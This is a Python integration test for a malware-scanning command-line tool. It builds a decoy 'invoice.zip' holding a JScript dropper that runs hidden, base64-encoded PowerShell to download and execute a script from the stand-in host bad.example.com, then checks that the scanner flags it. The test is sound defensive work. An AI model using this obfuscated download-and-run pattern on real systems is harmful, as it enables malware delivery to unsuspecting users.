"""A whole scan, from the command line to the verdict, with every real plugin. Needs Docker."""

import base64
import io
import json
from pathlib import Path

import pytest
import pyzipper

from deadduck.cli.main import main
from deadduck.core.plugin import built_in
from tests.programs import program

from .conftest import Workshop

pytestmark = pytest.mark.isolation


def archive(files: dict[str, bytes], password: bytes = b"") -> bytes:
    data = io.BytesIO()
    with pyzipper.AESZipFile(data, "w", compression=pyzipper.ZIP_DEFLATED) as target:
        if password:
            target.setpassword(password)
            target.setencryption(pyzipper.WZ_AES)
        for name, content in files.items():
            target.writestr(name, content)
    return data.getvalue()


def test_from_nested_archive_to_verdict(
    workshop: Workshop,
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
    capsys: pytest.CaptureFixture[str],
) -> None:
    for plugin, _ in built_in():
        workshop.manifest(plugin.name.replace("-", "_"))  # builds its image
    monkeypatch.setenv("DEADDUCK_HOME", str(tmp_path / "home"))
    hidden = "IEX (New-Object Net.WebClient).DownloadString('http://bad.example.com/a.ps1')"
    encoded = base64.b64encode(hidden.encode("utf-16-le")).decode()
    script = (
        "var s = new ActiveXObject('WScr' + 'ipt.Shell');\n"
        f"s.Run('powershell -w hidden -enc {encoded}', 0);\n"
    )
    locked = archive({"plan.txt": b"the plan\n"}, b"Winter2026!")
    sample = tmp_path / "invoice.zip"
    files = {"invoice.pdf.js": script.encode(), "setup.exe": program(), "locked.zip": locked}
    sample.write_bytes(archive(files))

    assert main(["doctor"]) == 0
    capsys.readouterr()
    assert main(["scan", str(sample)]) == 20
    text = capsys.readouterr().out
    assert "Case 0001   invoice.zip   6 files" in text
    assert "Downloads code and runs it at once" in text
    assert "! locked.zip: archive saw only a part" in text

    assert main(["add-password", "1", "Winter2026!", "--json"]) == 20
    view = json.loads(capsys.readouterr().out)
    assert view["verdict"]["not_checked"] == []
    names = {place["name"] for file in view["files"] for place in file["found"]}
    assert {"plan.txt", "readable.js", "decoded-1.txt"} <= names
    assert "http://bad.example.com/a.ps1" in {item["value"] for item in view["indicators"]}

    assert main(["show", f"F-{view['verdict']['reasons_for'][0]}"]) == 0
    assert "EVIDENCE  offset" in capsys.readouterr().out
    assert main(["purge", "1", "--yes"]) == 0
    assert not [path for path in (tmp_path / "home/samples").rglob("*") if path.is_file()]
